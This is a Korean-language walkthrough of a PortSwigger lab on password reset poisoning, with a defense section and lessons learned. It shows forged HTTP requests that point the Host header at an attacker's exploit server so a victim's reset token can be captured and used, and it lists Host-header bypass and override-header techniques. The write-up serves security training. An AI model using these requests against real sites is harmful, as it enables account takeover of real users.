# Lab: Basic password reset poisoning

## 개요

- **난이도**: Apprentice
- **주제**: HTTP Host header attacks — 비밀번호 재설정 포이즈닝(Password reset poisoning) / Host 헤더 기반 절대 URL 생성
- **링크**: https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning

## 목표

비밀번호 재설정 기능의 Host 헤더 처리 결함을 이용해 **`carlos` 계정에 로그인**한다.

- 내 계정: `wiener:peter`
- 피해자: `carlos` (메일에 포함된 링크를 무조건 클릭한다)
- 제공 도구: Exploit server (접근 로그 확인 가능) + Email client (`wiener` 의 메일 수신함)

## 배경 개념 — Host 헤더와 비밀번호 재설정 포이즈닝

```
[Host 헤더란]
  HTTP/1.1 에서 "어느 도메인에 대한 요청인가" 를 알려주는 필수 헤더.
  하나의 IP 에 여러 가상 호스트가 있을 때 라우팅에 사용된다.
  → 하지만 이 값은 결국 "클라이언트가 보낸 입력" 이므로 공격자가 임의로 바꿀 수 있다.

[문제가 되는 패턴]
  서버가 절대 URL(링크)을 만들 때 자신의 도메인을 설정값에서 가져오지 않고
  요청의 Host 헤더를 그대로 사용하는 경우.

    reset_link = "https://" + request.headers["Host"]
               + "/forgot-password?temp-forgot-password-token=" + token
```

```
[비밀번호 재설정 흐름]
  1) 사용자가 username/email 로 재설정 요청
  2) 서버가 일회용 토큰을 생성하고 DB 에 저장
  3) 토큰이 담긴 링크를 사용자 이메일로 발송
  4) 사용자가 링크 클릭 → 토큰 검증 → 새 비밀번호 설정

[포이즈닝]
  3) 단계의 "링크 도메인" 을 공격자 서버로 바꿔치기한다.
  피해자가 링크를 클릭하는 순간, 토큰이 공격자 서버 로그로 전송된다.
  공격자는 그 토큰을 진짜 사이트에 사용해 피해자 비밀번호를 바꾼다.
```

## 취약 지점

```
[근본 원인]
  1) POST /forgot-password 처리 시 재설정 링크의 호스트를 Host 헤더에서 가져온다.
  2) Host 헤더 값에 대한 화이트리스트 검증이 없다.
     (임의의 값을 넣어도 요청이 정상 처리되고 메일이 발송된다)
  3) 토큰은 피해자 계정에 대해 정상 발급되므로,
     유출되기만 하면 그대로 비밀번호 변경에 사용할 수 있다.
```

## 공격 단계

### 1단계 — 정상 재설정 흐름 관찰

로그인 페이지의 "Forgot your password?" 에서 내 계정 `wiener` 로 재설정을 요청한다.
Email client 에서 수신된 메일을 확인한다.

```
[메일 내용]
  https://<lab-host>/forgot-password?temp-forgot-password-token=<token>

[발견]
  재설정 링크에 토큰이 쿼리 파라미터로 포함된다.
  링크를 클릭하면 새 비밀번호 입력 폼이 나오고, 토큰과 함께 POST 된다.
```

### 2단계 — Host 헤더가 링크 생성에 쓰이는지 확인

Burp Proxy 의 HTTP history 에서 `POST /forgot-password` 요청을 Repeater 로 보낸다.
Host 헤더를 임의의 값으로 바꿔 전송한다.

```http
POST /forgot-password HTTP/1.1
Host: anything.example
Content-Type: application/x-www-form-urlencoded

csrf=<csrf>&username=wiener
```

```
[확인]
  요청은 정상 처리되고(에러 없음), Email client 에 새로 도착한 메일의 링크가
    https://anything.example/forgot-password?temp-forgot-password-token=<token>
  로 바뀌어 있다.
  → 서버가 Host 헤더를 그대로 사용해 재설정 링크를 생성한다는 증거.
```

### 3단계 — 피해자(carlos)에 대해 포이즈닝된 재설정 요청 전송

Host 헤더를 Exploit server 도메인으로, `username` 을 `carlos` 로 바꿔 전송한다.

```http
POST /forgot-password HTTP/1.1
Host: exploit-<id>.exploit-server.net
Content-Type: application/x-www-form-urlencoded

csrf=<csrf>&username=carlos
```

```
[결과]
  carlos 에게 다음 링크가 담긴 메일이 발송된다.
    https://exploit-<id>.exploit-server.net/forgot-password?temp-forgot-password-token=<carlos-token>
  carlos 가 링크를 클릭하면 토큰이 Exploit server 로 전송된다.
```

### 4단계 — Exploit server 접근 로그에서 토큰 확인

Exploit server 의 **Access log** 를 확인한다.

```
10.0.x.x  "GET /forgot-password?temp-forgot-password-token=<carlos-token> HTTP/1.1" 404 ...

[확인]
  피해자의 IP 에서 들어온 요청에 carlos 의 재설정 토큰이 그대로 남아 있다.
```

### 5단계 — 진짜 사이트에서 토큰 사용 → 비밀번호 변경

1단계에서 받은 내 재설정 링크(진짜 lab 도메인)를 열고,
URL 의 토큰 값만 확보한 carlos 의 토큰으로 교체한다.

```
https://<lab-host>/forgot-password?temp-forgot-password-token=<carlos-token>
```

새 비밀번호를 설정한 뒤 `carlos` / `<새 비밀번호>` 로 로그인하면 랩이 해결된다.

```
[정리]
  정상 재설정 흐름 관찰 → Host 헤더 변조 시 링크 도메인 변경 확인
    → Host=exploit-server, username=carlos 로 재설정 요청
    → 피해자 클릭 → Access log 에서 토큰 확인
    → 진짜 사이트에서 토큰으로 비밀번호 변경 → carlos 로그인
```

## Host 헤더 공격 테스트 방법론

```
[1] 임의의 Host 값 전송
  - 서버/프록시가 여전히 요청을 해당 앱으로 라우팅하는지 확인.
  - 응답(링크, 리다이렉트, 스크립트 src, 메일 본문)에 값이 반영되는지 확인.

[2] 검증 우회 시도 (기본 Host 변조가 막힐 때)
  - 포트 필드:      Host: <lab-host>:evil
  - 서브도메인 유사: Host: evil-<lab-host>
  - 중복 Host 헤더: Host: <lab-host> / Host: evil
  - 절대 URL 요청:  GET https://<lab-host>/ HTTP/1.1  + Host: evil
  - 들여쓴 헤더:    " Host: evil" (앞 공백으로 파서 차이 유발)

[3] Host 대체 헤더(override header)
  - X-Forwarded-Host, X-Host, X-Forwarded-Server, X-HTTP-Host-Override, Forwarded
  - 리버스 프록시 환경에서 앱이 이 값들을 Host 보다 우선 사용하는 경우가 많다.

[4] 영향 확인
  - 비밀번호 재설정 포이즈닝, 웹 캐시 포이즈닝, 인증 우회(localhost 위장),
    라우팅 기반 SSRF 등으로 연결되는지 확인.
```

## 방어

```
[근본 원칙]
  Host 헤더는 사용자 입력이다. 절대 URL 생성에 그대로 쓰지 않는다.

[구체적 방어]
  1. 설정값 기반 도메인 사용
     - 재설정 링크 등 절대 URL 은 서버 설정(예: SITE_URL)에 고정된 도메인으로 생성.
     - 가능하면 상대 URL 을 사용.

  2. Host 헤더 화이트리스트 검증
     - 허용된 도메인 목록과 일치하지 않으면 요청을 거부.
     - 예) Django ALLOWED_HOSTS, 프록시 단의 server_name 강제.

  3. Override 헤더 비활성화
     - X-Forwarded-Host 등은 신뢰된 프록시에서 온 경우에만 처리하고, 기본은 무시.

  4. 가상 호스트 분리
     - 내부 전용 사이트를 공개 사이트와 같은 서버/IP 에 두지 않는다.

  5. 재설정 토큰 자체의 피해 최소화
     - 짧은 만료 시간, 일회용, 사용 후 즉시 폐기.
     - 재설정 요청 시 기존 세션/토큰 무효화, 비정상 요청 로깅.
```

## 핵심 정리

- `POST /forgot-password` 에서 **재설정 링크의 도메인을 Host 헤더에서 가져오고, 검증하지 않은 것**이 근본 원인이다.
- Host 헤더를 Exploit server 로, `username` 을 `carlos` 로 바꾸자, 피해자에게 발송된 재설정 링크가 공격자 서버를 가리켰다.
- 피해자가 링크를 클릭하면서 carlos 의 유효한 재설정 토큰이 Access log 에 남았고, 이를 진짜 사이트에 사용해 비밀번호를 변경했다.
- 방어의 핵심은 **절대 URL 을 설정값 기반으로 생성 + Host/Override 헤더 화이트리스트 검증**이다.

## 배운 점

- Host 헤더는 라우팅용 메타데이터처럼 보이지만 결국 사용자 입력이며, 서버가 이를 링크·리다이렉트·메일에 반영하는 순간 공격 표면이 된다.
- 토큰 자체를 깨뜨릴 필요 없이, "토큰이 담긴 링크의 목적지" 만 바꿔도 계정 탈취가 가능하다는 점이 이 공격의 핵심이다.
- Exploit server 의 Access log 는 피해자 상호작용(클릭)으로 유출되는 값을 확인하는 표준 수단이다.
- 같은 Host 헤더 신뢰 문제가 웹 캐시 포이즈닝(16장), 인증 우회, SSRF 로도 확장됨을 함께 기억해 둔다.
